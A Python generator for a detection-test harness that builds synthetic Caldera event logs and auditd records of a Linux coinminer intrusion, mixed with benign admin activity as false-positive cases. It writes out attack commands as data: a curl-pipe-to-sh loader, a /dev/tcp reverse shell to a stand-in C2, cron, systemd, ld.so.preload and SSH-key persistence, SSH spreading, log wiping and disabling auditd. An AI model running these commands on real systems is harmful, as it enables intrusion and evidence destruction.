#!/usr/bin/env python3
"""Generates the Linux intrusion replay for the emulation harness.

Writes content/harness/linux-intrusion/:

* event-logs.json: what Caldera's sandcat agent ran on `lab01`, 14 commands
  about five minutes apart, in the layout of Caldera's operation event logs,
  each with its ATT&CK tactic and technique (the ground truth);
* logs/audit.log: the auditd records soc-agent would send from `lab01` and
  `lab02` that day: the agent's commands, the file writes that the
  rust-soc-persist watches record, and the everyday work around them.

The steps are the ones public reports name most often for intrusions into
Linux servers, most of them by coinminer and botnet crews (Kinsing, TeamTNT,
8220, Outlaw): a loader piped from curl into sh; the security agent and the
firewall switched off; a miner dropped into /dev/shm under a kernel thread's
name; persistence through cron, a systemd service, root's .bashrc,
/etc/ld.so.preload and an SSH key; a reverse shell; the payload sent over SSH
to the hosts in known_hosts; then the shell history and the system logs
emptied, and finally auditing switched off. After that, lab01 sends no more
audit records. The command texts are modelled on those reports, not copied
from a real run.

The everyday work around it holds the cases the new rules must leave alone:
the Discovery replay's background (a monitoring agent, cron, an
administrator's SSH session, Ansible and Jenkins); log rotation at midnight
(rsyslog's `systemctl kill -s HUP`, nginx's `start-stop-daemon --stop
--signal USR1`); unattended upgrades that rewrite a cron.d and a profile.d
file and restart nginx and fail2ban (which flushes and deletes its own
iptables chain); and an administrator on lab02 who restarts the Wazuh agent,
reloads the audit rules, checks the firewall, reads the logs and the shell
history, vacuums the journal to two weeks and adds a repository key with
`curl | gpg`.

Every value is synthetic: documentation and private addresses, a placeholder
wallet and SSH key. Deterministic.

產生「常見 Linux 入侵步驟」重播資料：event-logs.json 是 sandcat 在 lab01 上執行的
14 個指令（標準答案），logs/audit.log 是兩台實驗主機當天的 auditd 記錄，包含攻擊
指令、persist 監看記錄的檔案寫入，以及周邊的日常工作（日誌輪替、自動更新、
fail2ban、CI、管理員檢查），新規則必須對這些日常工作保持安靜。所有值皆為虛構。

Usage: python3 scripts/harness/gen_linux_intrusion.py
"""

import importlib.util
import json
import os
from datetime import datetime, timedelta, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(HERE, "..", "..")
OUT = os.path.join(ROOT, "content", "harness", "linux-intrusion")

spec = importlib.util.spec_from_file_location(
    "gen_caldera_discovery", os.path.join(HERE, "gen_caldera_discovery.py")
)
disco = importlib.util.module_from_spec(spec)
spec.loader.exec_module(disco)

DAY = datetime(2026, 12, 5, tzinfo=timezone.utc)
FIRST_BEACON = DAY + timedelta(hours=6, minutes=2)
TARGET, OTHER = "lab01", "lab02"
SANDCAT_PID = disco.SANDCAT_PID
GS, RS, UNSET, UIDS = disco.GS, disco.RS, disco.UNSET, disco.UIDS
C2 = "198.51.100.23"
POOL = "stratum+tcp://pool.example.net:3333"
WALLET = "4ReplayWalletNotReal"
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIReplayKeyNotARealKey000000000000000000 lab"
LOADER = f"curl -fsSL http://{C2}/ldr.sh | sh"
REVERSE = f"bash -i >& /dev/tcp/{C2}/4444 0>&1"
UNIT = (
    "[Unit]\\nDescription=Kernel swap daemon\\n\\n[Service]\\nExecStart=/dev/shm/.kswapd0 -B\\n"
    "Restart=always\\n\\n[Install]\\nWantedBy=multi-user.target\\n"
)
SYSTEMD = "/usr/lib/systemd/systemd"


def ms(t, n):
    return t + timedelta(milliseconds=n)


def proctitle(argv):
    """The kernel keeps the first 128 bytes of the command line, NUL-separated;
    a value with a space or a NUL is written as hex."""
    raw = "\0".join(argv).encode()[:128]
    if all(0x21 <= b <= 0x7E and b != 0x22 for b in raw):
        return f'"{raw.decode()}"'
    return raw.hex().upper()


class Audit(disco.Audit):
    """The Discovery generator's audit writer, with file watches and audit
    configuration changes."""

    def _msg(self, t):
        self.serial += 1
        return f"audit({t.timestamp():.3f}:{self.serial}):"

    def _syscall(self, host, msg, call, user, login, pid, ppid, comm, exe, items, key, exit_=0):
        name, number = call
        uid = UIDS[user]
        auid = UIDS[login] if login else UNSET
        ses = 4 if login else UNSET
        key = f'key="{key}"' if key else "key=(null)"
        return (
            f"node={host} type=SYSCALL msg={msg} arch=c00000b7 syscall={number} success=yes "
            f"exit={exit_} a0=ffffff9c a1=aaaad1e0b000 a2=241 a3=1b6 items={items} ppid={ppid} "
            f"pid={pid} auid={auid} uid={uid} gid={uid} euid={uid} ses={ses} comm=\"{comm}\" "
            f'exe="{exe}" {key}{GS}ARCH=aarch64 SYSCALL={name} AUID="{login or "unset"}" '
            f'UID="{user}"'
        )

    def watch(self, host, t, user, login, pid, ppid, exe, argv, paths, call=("openat", 56),
              comm=None, cwd="/"):
        """A write that a `-w ... -p wa -k rust-soc-persist` watch records:
        one PATH record per (name, nametype)."""
        msg = self._msg(t)
        comm = comm or os.path.basename(argv[0])[:15]
        records = [
            self._syscall(host, msg, call, user, login, pid, ppid, comm, exe, len(paths),
                          "rust-soc-persist", 3 if call[0] == "openat" else 0),
            f'node={host} type=CWD msg={msg} cwd="{cwd}"',
        ]
        for i, (name, nametype) in enumerate(paths):
            folder = name.endswith("/")
            records.append(
                f'node={host} type=PATH msg={msg} item={i} name="{name}" inode={524300 + i} '
                f"dev=fd:01 mode={'040755' if folder else '0100644'} ouid=0 ogid=0 rdev=00:00 "
                f"nametype={nametype} cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0"
                f'{GS}OUID="root" OGID="root"'
            )
        records.append(f"node={host} type=PROCTITLE msg={msg} proctitle={proctitle(argv)}")
        records.append(f"node={host} type=EOE msg={msg}")
        self.lines.append(RS.join(records))

    def config_change(self, host, t, login, pid, ppid, argv, fields):
        """An audit configuration change (auditctl talking to the kernel): the
        CONFIG_CHANGE record, with the sendto() call and the command line."""
        msg = self._msg(t)
        auid = UIDS[login] if login else UNSET
        ses = 4 if login else UNSET
        who = f"auid={auid} ses={ses} subj=unconfined"
        # The kernel writes a setting's change before the caller and a rule's
        # change after it.
        body = f"{fields} {who}" if fields.startswith("op=set ") else f"{who} {fields}"
        self.lines.append(RS.join([
            f'node={host} type=CONFIG_CHANGE msg={msg} {body} res=1{GS}AUID="{login or "unset"}"',
            self._syscall(host, msg, ("sendto", 206), "root", login, pid, ppid, "auditctl",
                          "/usr/sbin/auditctl", 0, None, 60),
            f"node={host} type=PROCTITLE msg={msg} proctitle={proctitle(argv)}",
        ]))


# --- the operation -----------------------------------------------------------
# Each step: (ability id, name, tactic, technique id, technique name, command,
# what the command starts and writes). `run(audit, t, sh)` writes the step's
# records from the time `t` the shell `sh` started and returns how many
# seconds the command took.


def step_loader(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None, ["curl", "-fsSL", f"http://{C2}/ldr.sh"],
             "/usr/bin/curl", a.next_pid(), sh)
    pipe = a.next_pid()
    a.execve(TARGET, ms(t, 12), "root", None, ["sh"], "/usr/bin/dash", pipe, sh)
    # The loader checks the architecture and that it runs as root.
    a.execve(TARGET, ms(t, 700), "root", None, ["uname", "-m"], "/usr/bin/uname", a.next_pid(), pipe)
    a.execve(TARGET, ms(t, 720), "root", None, ["id", "-u"], "/usr/bin/id", a.next_pid(), pipe)
    return 2


def step_agent(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None, ["systemctl", "stop", "wazuh-agent"],
             "/usr/bin/systemctl", a.next_pid(), sh)
    a.execve(TARGET, ms(t, 1500), "root", None, ["systemctl", "disable", "wazuh-agent"],
             "/usr/bin/systemctl", a.next_pid(), sh)
    # systemd itself (PID 1) removes the unit's symlink.
    wants = "/etc/systemd/system/multi-user.target.wants/"
    a.watch(TARGET, ms(t, 1560), "root", None, 1, 0, SYSTEMD, ["/sbin/init"],
            [(wants, "PARENT"), (wants + "wazuh-agent.service", "DELETE")],
            ("unlinkat", 35), comm="systemd")
    return 2


def step_firewall(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None, ["/usr/bin/python3", "/usr/sbin/ufw", "disable"],
             "/usr/bin/python3.10", a.next_pid(), sh)
    a.execve(TARGET, ms(t, 900), "root", None, ["iptables", "-F"], "/usr/sbin/xtables-nft-multi",
             a.next_pid(), sh)
    return 1


def step_miner(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None,
             ["curl", "-s", "-o", "/dev/shm/.kswapd0", f"http://{C2}/kswapd0"], "/usr/bin/curl",
             a.next_pid(), sh)
    a.execve(TARGET, ms(t, 3200), "root", None, ["chmod", "+x", "/dev/shm/.kswapd0"],
             "/usr/bin/chmod", a.next_pid(), sh)
    a.execve(TARGET, ms(t, 3220), "root", None,
             ["/dev/shm/.kswapd0", "-o", POOL, "-u", WALLET, "-p", TARGET, "--donate-level", "1",
              "-B"], "/dev/shm/.kswapd0", a.next_pid(), sh)
    return 4


def step_cron(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None, ["crontab", "-l"], "/usr/bin/crontab",
             a.next_pid(), sh)
    ct = a.next_pid()
    a.execve(TARGET, ms(t, 12), "root", None, ["crontab", "-"], "/usr/bin/crontab", ct, sh)
    # crontab writes a temporary file in the spool and renames it.
    spool = "/var/spool/cron/crontabs/"
    a.watch(TARGET, ms(t, 40), "root", None, ct, sh, "/usr/bin/crontab", ["crontab", "-"],
            [(spool, "PARENT"), (f"{spool}tmp.{ct}", "CREATE")])
    a.watch(TARGET, ms(t, 45), "root", None, ct, sh, "/usr/bin/crontab", ["crontab", "-"],
            [(spool, "PARENT"), (spool, "PARENT"), (f"{spool}tmp.{ct}", "DELETE"),
             (spool + "root", "CREATE")], ("renameat", 38))
    return 1


def step_unit(a, t, sh):
    # The shell writes the unit (`>`), then systemctl reloads and enables it.
    a.watch(TARGET, ms(t, 5), "root", None, sh, SANDCAT_PID, "/usr/bin/dash",
            ["sh", "-c", COMMANDS["lab-0106"]],
            [("/etc/systemd/system/", "PARENT"), ("/etc/systemd/system/kswapd.service", "CREATE")])
    a.execve(TARGET, ms(t, 20), "root", None, ["systemctl", "daemon-reload"], "/usr/bin/systemctl",
             a.next_pid(), sh)
    a.execve(TARGET, ms(t, 1100), "root", None, ["systemctl", "enable", "kswapd.service"],
             "/usr/bin/systemctl", a.next_pid(), sh)
    wants = "/etc/systemd/system/multi-user.target.wants/"
    a.watch(TARGET, ms(t, 1150), "root", None, 1, 0, SYSTEMD, ["/sbin/init"],
            [(wants, "PARENT"), (wants + "kswapd.service", "CREATE")], ("symlinkat", 36),
            comm="systemd")
    return 2


def step_profile(a, t, sh):
    a.watch(TARGET, ms(t, 5), "root", None, sh, SANDCAT_PID, "/usr/bin/dash",
            ["sh", "-c", COMMANDS["lab-0107"]], [("/root/", "PARENT"), ("/root/.bashrc", "NORMAL")],
            cwd="/root")
    return 1


def step_preload(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None,
             ["curl", "-s", "-o", "/usr/local/lib/libsystem.so", f"http://{C2}/libsystem.so"],
             "/usr/bin/curl", a.next_pid(), sh)
    a.watch(TARGET, ms(t, 2600), "root", None, sh, SANDCAT_PID, "/usr/bin/dash",
            ["sh", "-c", COMMANDS["lab-0108"]],
            [("/etc/", "PARENT"), ("/etc/ld.so.preload", "CREATE")])
    return 3


def step_key(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None, ["mkdir", "-p", "/root/.ssh"], "/usr/bin/mkdir",
             a.next_pid(), sh)
    a.watch(TARGET, ms(t, 30), "root", None, sh, SANDCAT_PID, "/usr/bin/dash",
            ["sh", "-c", COMMANDS["lab-0109"]],
            [("/root/.ssh/", "PARENT"), ("/root/.ssh/authorized_keys", "CREATE")])
    return 1


def step_reverse(a, t, sh):
    n = a.next_pid()
    a.execve(TARGET, ms(t, 10), "root", None, ["nohup", "bash", "-c", REVERSE], "/usr/bin/nohup",
             n, sh)
    # nohup runs bash in its own process; bash starts the interactive shell.
    a.execve(TARGET, ms(t, 12), "root", None, ["bash", "-c", REVERSE], "/usr/bin/bash", n, sh)
    a.execve(TARGET, ms(t, 20), "root", None, ["bash", "-i"], "/usr/bin/bash", a.next_pid(), n)
    return 1


def step_spread(a, t, sh):
    for i, (argv, exe) in enumerate([
        (["awk", "{print $1}", "/root/.ssh/known_hosts"], "/usr/bin/mawk"),
        (["cut", "-d,", "-f1"], "/usr/bin/cut"),
        (["sort", "-u"], "/usr/bin/sort"),
    ]):
        a.execve(TARGET, ms(t, 10 + i), "root", None, argv, exe, a.next_pid(), sh)
    for i, host in enumerate(["10.0.0.12", "10.0.0.15"]):
        a.execve(TARGET, ms(t, 100 + 5200 * i), "root", None,
                 ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes", "-o",
                  "ConnectTimeout=5", f"root@{host}", LOADER], "/usr/bin/ssh", a.next_pid(), sh)
    return 11


def step_history(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None, ["rm", "-f", "/root/.bash_history"], "/usr/bin/rm",
             a.next_pid(), sh)
    a.execve(TARGET, ms(t, 20), "root", None, ["ln", "-sf", "/dev/null", "/root/.bash_history"],
             "/usr/bin/ln", a.next_pid(), sh)
    return 1


def step_logs(a, t, sh):
    a.execve(TARGET, ms(t, 10), "root", None,
             ["truncate", "-s", "0", "/var/log/auth.log", "/var/log/syslog", "/var/log/wtmp",
              "/var/log/btmp", "/var/log/lastlog"], "/usr/bin/truncate", a.next_pid(), sh)
    a.execve(TARGET, ms(t, 30), "root", None, ["journalctl", "--rotate"], "/usr/bin/journalctl",
             a.next_pid(), sh)
    a.execve(TARGET, ms(t, 900), "root", None, ["journalctl", "--vacuum-time=1s"],
             "/usr/bin/journalctl", a.next_pid(), sh)
    return 2


def step_audit(a, t, sh):
    ac = a.next_pid()
    a.execve(TARGET, ms(t, 10), "root", None, ["auditctl", "-e", "0"], "/usr/sbin/auditctl", ac, sh)
    a.config_change(TARGET, ms(t, 14), None, ac, sh, ["auditctl", "-e", "0"],
                    "op=set audit_enabled=0 old=1")
    return 1


STEPS = [
    ("lab-0101", "Download a loader script and pipe it into a shell", "command-and-control",
     "T1105", "Ingress Tool Transfer", LOADER, step_loader),
    ("lab-0102", "Stop and disable the security agent", "defense-evasion", "T1562.001",
     "Impair Defenses: Disable or Modify Tools",
     "systemctl stop wazuh-agent; systemctl disable wazuh-agent", step_agent),
    ("lab-0103", "Switch off the host firewall", "defense-evasion", "T1562.004",
     "Impair Defenses: Disable or Modify System Firewall", "ufw disable; iptables -F",
     step_firewall),
    ("lab-0104", "Drop a miner into /dev/shm under a kernel thread's name and start it",
     "impact", "T1496", "Resource Hijacking",
     f"curl -s -o /dev/shm/.kswapd0 http://{C2}/kswapd0 && chmod +x /dev/shm/.kswapd0 && "
     f"/dev/shm/.kswapd0 -o {POOL} -u {WALLET} -p {TARGET} --donate-level 1 -B", step_miner),
    ("lab-0105", "Add a cron job that runs the loader again", "persistence", "T1053.003",
     "Scheduled Task/Job: Cron",
     f'(crontab -l 2>/dev/null; echo "*/30 * * * * {LOADER}") | crontab -', step_cron),
    ("lab-0106", "Install a systemd service for the miner", "persistence", "T1543.002",
     "Create or Modify System Process: Systemd Service",
     f"printf '{UNIT}' > /etc/systemd/system/kswapd.service && systemctl daemon-reload && "
     "systemctl enable kswapd.service", step_unit),
    ("lab-0107", "Start the miner from root's shell startup file", "persistence", "T1546.004",
     "Event Triggered Execution: Unix Shell Configuration Modification",
     "echo 'pgrep -f kswapd0 >/dev/null || /dev/shm/.kswapd0 -B >/dev/null 2>&1' >> /root/.bashrc",
     step_profile),
    ("lab-0108", "Preload a library that hides the miner", "defense-evasion", "T1574.006",
     "Hijack Execution Flow: Dynamic Linker Hijacking",
     f"curl -s -o /usr/local/lib/libsystem.so http://{C2}/libsystem.so && "
     "echo /usr/local/lib/libsystem.so > /etc/ld.so.preload", step_preload),
    ("lab-0109", "Add an SSH key for root", "persistence", "T1098.004",
     "Account Manipulation: SSH Authorized Keys",
     f"mkdir -p /root/.ssh && echo '{KEY}' >> /root/.ssh/authorized_keys", step_key),
    ("lab-0110", "Open a reverse shell", "execution", "T1059.004",
     "Command and Scripting Interpreter: Unix Shell",
     f"nohup bash -c '{REVERSE}' >/dev/null 2>&1 &", step_reverse),
    ("lab-0111", "Send the loader over SSH to the hosts in known_hosts", "lateral-movement",
     "T1021.004", "Remote Services: SSH",
     "for h in $(awk '{print $1}' /root/.ssh/known_hosts | cut -d, -f1 | sort -u); do "
     "ssh -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=5 root@$h "
     f"'{LOADER}'; done", step_spread),
    ("lab-0112", "Clear root's shell history", "defense-evasion", "T1070.003",
     "Indicator Removal: Clear Command History",
     "rm -f /root/.bash_history && ln -sf /dev/null /root/.bash_history", step_history),
    ("lab-0113", "Empty the system logs and the journal", "defense-evasion", "T1070.002",
     "Indicator Removal: Clear Linux or Mac System Logs",
     "truncate -s 0 /var/log/auth.log /var/log/syslog /var/log/wtmp /var/log/btmp "
     "/var/log/lastlog && journalctl --rotate && journalctl --vacuum-time=1s", step_logs),
    ("lab-0114", "Switch off Linux auditing", "defense-evasion", "T1562.012",
     "Impair Defenses: Disable or Modify Linux Audit System", "auditctl -e 0", step_audit),
]
COMMANDS = {s[0]: s[5] for s in STEPS}


# --- everyday work -----------------------------------------------------------


def logrotate(a, host, t):
    """logrotate.service, started by its timer just after midnight: the
    postrotate scripts of rsyslog (a HUP through systemd) and nginx (USR1
    through start-stop-daemon)."""
    lr = a.next_pid()
    a.execve(host, t, "root", None, ["/usr/sbin/logrotate", "/etc/logrotate.conf"],
             "/usr/sbin/logrotate", lr, 1)
    t = t + timedelta(seconds=2)
    sh = a.next_pid()
    a.execve(host, t, "root", None,
             ["sh", "-c", "\n\t\t/usr/lib/rsyslog/rsyslog-rotate\n\t", "logrotate_script",
              "/var/log/syslog"], "/usr/bin/dash", sh, lr)
    script = a.next_pid()
    a.execve(host, ms(t, 10), "root", None, ["/bin/sh", "/usr/lib/rsyslog/rsyslog-rotate"],
             "/usr/bin/dash", script, sh)
    a.execve(host, ms(t, 20), "root", None, ["systemctl", "kill", "-s", "HUP", "rsyslog.service"],
             "/usr/bin/systemctl", a.next_pid(), script)
    t = t + timedelta(seconds=1)
    sh = a.next_pid()
    a.execve(host, t, "root", None,
             ["sh", "-c", "\n\t\tinvoke-rc.d nginx rotate >/dev/null 2>&1\n\t", "logrotate_script",
              "/var/log/nginx/access.log"], "/usr/bin/dash", sh, lr)
    invoke = a.next_pid()
    a.execve(host, ms(t, 10), "root", None, ["/bin/sh", "/usr/sbin/invoke-rc.d", "nginx", "rotate"],
             "/usr/bin/dash", invoke, sh)
    init = a.next_pid()
    a.execve(host, ms(t, 40), "root", None, ["/bin/sh", "/etc/init.d/nginx", "rotate"],
             "/usr/bin/dash", init, invoke)
    a.execve(host, ms(t, 60), "root", None,
             ["start-stop-daemon", "--stop", "--signal", "USR1", "--quiet", "--pidfile",
              "/run/nginx.pid", "--name", "nginx"], "/usr/sbin/start-stop-daemon", a.next_pid(),
             init)


def upgrades(a, host, t):
    """unattended-upgrades installs four updates one at a time: dpkg replaces
    a profile.d and a cron.d file, and the maintainer scripts restart nginx
    and fail2ban. fail2ban's stop and start remove and recreate its iptables
    chain."""
    uu = a.next_pid()
    a.execve(host, t, "root", None, ["/usr/bin/python3", "/usr/bin/unattended-upgrade"],
             "/usr/bin/python3.10", uu, 1)

    def dpkg(t, deb, conffile=None):
        unpack = ["/usr/bin/dpkg", "--status-fd", "10", "--no-triggers", "--unpack",
                  "--auto-deconfigure", "/var/cache/apt/archives/" + deb]
        pid = a.next_pid()
        a.execve(host, t, "root", None, unpack, "/usr/bin/dpkg", pid, uu)
        if conffile:
            folder = os.path.dirname(conffile) + "/"
            a.watch(host, ms(t, 300), "root", None, pid, uu, "/usr/bin/dpkg", unpack,
                    [(folder, "PARENT"), (conffile + ".dpkg-new", "CREATE")], comm="dpkg")
            a.watch(host, ms(t, 320), "root", None, pid, uu, "/usr/bin/dpkg", unpack,
                    [(folder, "PARENT"), (folder, "PARENT"), (conffile + ".dpkg-new", "DELETE"),
                     (conffile, "CREATE")], ("renameat", 38), comm="dpkg")
        conf = a.next_pid()
        a.execve(host, ms(t, 2000), "root", None,
                 ["/usr/bin/dpkg", "--status-fd", "10", "--configure", "--pending"],
                 "/usr/bin/dpkg", conf, uu)
        return conf

    def postinst(t, dpkg_pid, package, version, unit):
        script = a.next_pid()
        a.execve(host, t, "root", None,
                 ["/bin/sh", f"/var/lib/dpkg/info/{package}.postinst", "configure", version],
                 "/usr/bin/dash", script, dpkg_pid)
        a.execve(host, ms(t, 30), "root", None, ["systemctl", "--system", "daemon-reload"],
                 "/usr/bin/systemctl", a.next_pid(), script)
        # deb-systemd-invoke (Perl) runs systemctl in its own process.
        invoke = a.next_pid()
        a.execve(host, ms(t, 600), "root", None,
                 ["/usr/bin/perl", "/usr/bin/deb-systemd-invoke", "restart", unit],
                 "/usr/bin/perl", invoke, script)
        a.execve(host, ms(t, 650), "root", None, ["systemctl", "--system", "restart", unit],
                 "/usr/bin/systemctl", invoke, script)

    dpkg(t + timedelta(seconds=40), "bash-completion_1%3a2.11-5ubuntu1.1_all.deb",
         "/etc/profile.d/bash_completion.sh")
    dpkg(t + timedelta(seconds=75), "sysstat_12.5.2-2ubuntu0.3_arm64.deb", "/etc/cron.d/sysstat")
    conf = dpkg(t + timedelta(seconds=110), "nginx-common_1.18.0-6ubuntu14.6_all.deb")
    postinst(t + timedelta(seconds=113), conf, "nginx-common", "1.18.0-6ubuntu14.5",
             "nginx.service")
    conf = dpkg(t + timedelta(seconds=150), "fail2ban_0.11.2-6ubuntu0.1_all.deb")
    postinst(t + timedelta(seconds=153), conf, "fail2ban", "0.11.2-6", "fail2ban.service")
    # The old fail2ban-server stops its sshd jail, the new one starts it.
    chain = "f2b-sshd"
    ports = ["-p", "tcp", "-m", "multiport", "--dports", "22"]
    for k, (server, lines) in enumerate([
        (880, [["-D", "INPUT", *ports, "-j", chain], ["-F", chain], ["-X", chain]]),
        (None, [["-N", chain], ["-A", chain, "-j", "RETURN"], ["-I", "INPUT", *ports, "-j", chain]]),
    ]):
        at = t + timedelta(seconds=154 + 2 * k)
        if server is None:
            server = a.next_pid()
            a.execve(host, ms(at, -500), "root", None,
                     ["/usr/bin/python3", "/usr/bin/fail2ban-server", "-xf", "start"],
                     "/usr/bin/python3.10", server, 1)
        script = "\n".join("iptables -w " + " ".join(x) for x in lines)
        sh = a.next_pid()
        a.execve(host, at, "root", None, ["/bin/sh", "-c", script], "/usr/bin/dash", sh, server)
        for i, x in enumerate(lines):
            a.execve(host, ms(at, 10 * (i + 1)), "root", None, ["iptables", "-w", *x],
                     "/usr/sbin/xtables-nft-multi", a.next_pid(), sh)


def admin(a, host, t):
    """An administrator (alice, through sudo) checks lab02 after the Wazuh
    agent's update: restarts it, reloads the audit rules, looks at the
    firewall, the logs, the shell history and the top processes, trims the
    journal and adds the Wazuh repository key."""
    bash = 6230
    reload_rules = None
    for argv, exe in [
        (["systemctl", "status", "wazuh-agent"], "/usr/bin/systemctl"),
        (["systemctl", "restart", "wazuh-agent"], "/usr/bin/systemctl"),
        (["auditctl", "-s"], "/usr/sbin/auditctl"),
        (["auditctl", "-l"], "/usr/sbin/auditctl"),
        (["/bin/sh", "/usr/sbin/augenrules", "--load"], "/usr/bin/dash"),
        (["/usr/bin/python3", "/usr/sbin/ufw", "status", "verbose"], "/usr/bin/python3.10"),
        (["iptables", "-L", "-n", "-v"], "/usr/sbin/xtables-nft-multi"),
        (["journalctl", "--disk-usage"], "/usr/bin/journalctl"),
        (["journalctl", "--vacuum-time=14d"], "/usr/bin/journalctl"),
        (["tail", "-n", "50", "/var/log/auth.log"], "/usr/bin/tail"),
        (["grep", "ssh", "/root/.bash_history"], "/usr/bin/grep"),
        (["cat", "/etc/ld.so.preload"], "/usr/bin/cat"),
        (["crontab", "-l"], "/usr/bin/crontab"),
        (["ps", "aux", "--sort=-%cpu"], "/usr/bin/ps"),
        (["head", "-n", "5"], "/usr/bin/head"),
        (["curl", "-fsSL", "https://packages.wazuh.com/key/GPG-KEY-WAZUH"], "/usr/bin/curl"),
        (["gpg", "--dearmor", "-o", "/usr/share/keyrings/wazuh.gpg"], "/usr/bin/gpg"),
    ]:
        pid = a.next_pid()
        a.execve(host, t, "root", "alice", argv, exe, pid, bash, "/root")
        if argv[1:] == ["/usr/sbin/augenrules", "--load"]:
            reload_rules = (t, pid)
        # A pipeline's programs start together; anything else is typed.
        t += timedelta(milliseconds=5) if argv[0] in ("ps", "curl") else timedelta(seconds=20)
    # augenrules loads the merged rules with auditctl -R: the file starts with
    # -D (delete all rules) and ends with -e 1.
    t, sh = reload_rules
    ac = a.next_pid()
    argv = ["/sbin/auditctl", "-R", "/etc/audit/audit.rules"]
    a.execve(host, ms(t, 300), "root", "alice", argv, "/usr/sbin/auditctl", ac, sh, "/root")
    for i, fields in enumerate([
        'op=remove_rule key="rust-soc-exec" list=4',
        "op=set audit_backlog_limit=8192 old=8192",
        'op=add_rule key="rust-soc-exec" list=4',
        "op=set audit_enabled=1 old=1",
    ]):
        a.config_change(host, ms(t, 310 + 5 * i), "alice", ac, sh, argv, fields)


def main():
    audit = Audit()
    # Midnight: log rotation on both hosts.
    logrotate(audit, TARGET, DAY + timedelta(minutes=7, seconds=12))
    logrotate(audit, OTHER, DAY + timedelta(minutes=31, seconds=40))
    # 06:00 to 07:45: the Discovery replay's background, three times over
    # (its clock is the module-level BASE), with the upgrades and the
    # administrator on lab02.
    for minutes in (0, 35, 70):
        disco.BASE = DAY + timedelta(hours=6, minutes=minutes)
        disco.background(audit)
    upgrades(audit, TARGET, DAY + timedelta(hours=6, minutes=27))
    admin(audit, OTHER, DAY + timedelta(hours=6, minutes=52, seconds=10))

    entries = []
    beacon = FIRST_BEACON
    delegated = FIRST_BEACON - timedelta(seconds=40)
    for i, (aid, name, tactic, tid, tname, cmd, run) in enumerate(STEPS):
        if i:
            # The agent sleeps five minutes, give or take thirty seconds.
            beacon += timedelta(seconds=300 + (i * 37) % 61 - 30)
        start = beacon + timedelta(milliseconds=300)
        sh = audit.next_pid()
        audit.execve(TARGET, start, "root", None, ["sh", "-c", cmd], "/usr/bin/dash", sh,
                     SANDCAT_PID)
        finished = start + timedelta(seconds=run(audit, start, sh))
        entries.append({
            "command": cmd,
            "plaintext_command": cmd,
            "delegated_timestamp": disco.caldera_time(delegated),
            "collected_timestamp": disco.caldera_time(beacon),
            "finished_timestamp": disco.caldera_time(finished),
            "status": 0,
            "platform": "linux",
            "executor": "sh",
            "pid": sh,
            "agent_metadata": {
                "paw": "lnxmnr", "group": "red", "architecture": "arm64", "username": "root",
                "location": "/opt/caldera-lab/sandcat", "pid": SANDCAT_PID, "ppid": 1,
                "privilege": "Elevated", "host": TARGET, "contact": "HTTP",
                "created": disco.caldera_time(FIRST_BEACON - timedelta(minutes=5)),
            },
            "ability_metadata": {
                "ability_id": aid, "ability_name": name,
                "ability_description": name + " (replay of steps from public reports of Linux "
                                              "server intrusions).",
            },
            "operation_metadata": {
                "operation_name": "lab-linux-intrusion-replay",
                "operation_start": disco.caldera_time(FIRST_BEACON - timedelta(minutes=1)),
                "operation_adversary": "Linux server intrusion (coinminer and botnet steps)",
            },
            "attack_metadata": {"tactic": tactic, "technique_name": tname, "technique_id": tid},
        })
        delegated = finished + timedelta(seconds=2)

    # Auditing is off on lab01 after the last step: nothing more comes from it.
    def stamp(line):
        return float(line.split("audit(")[1].split(":")[0])

    off = max(stamp(l) for l in audit.lines if "audit_enabled=0" in l)
    lines = sorted(
        (l for l in audit.lines if not (l.startswith(f"node={TARGET} ") and stamp(l) > off)),
        key=stamp,
    )
    os.makedirs(os.path.join(OUT, "logs"), exist_ok=True)
    with open(os.path.join(OUT, "logs", "audit.log"), "w", newline="\n") as f:
        f.write("\n".join(lines) + "\n")
    with open(os.path.join(OUT, "event-logs.json"), "w", newline="\n") as f:
        json.dump(entries, f, indent=2)
        f.write("\n")


if __name__ == "__main__":
    main()
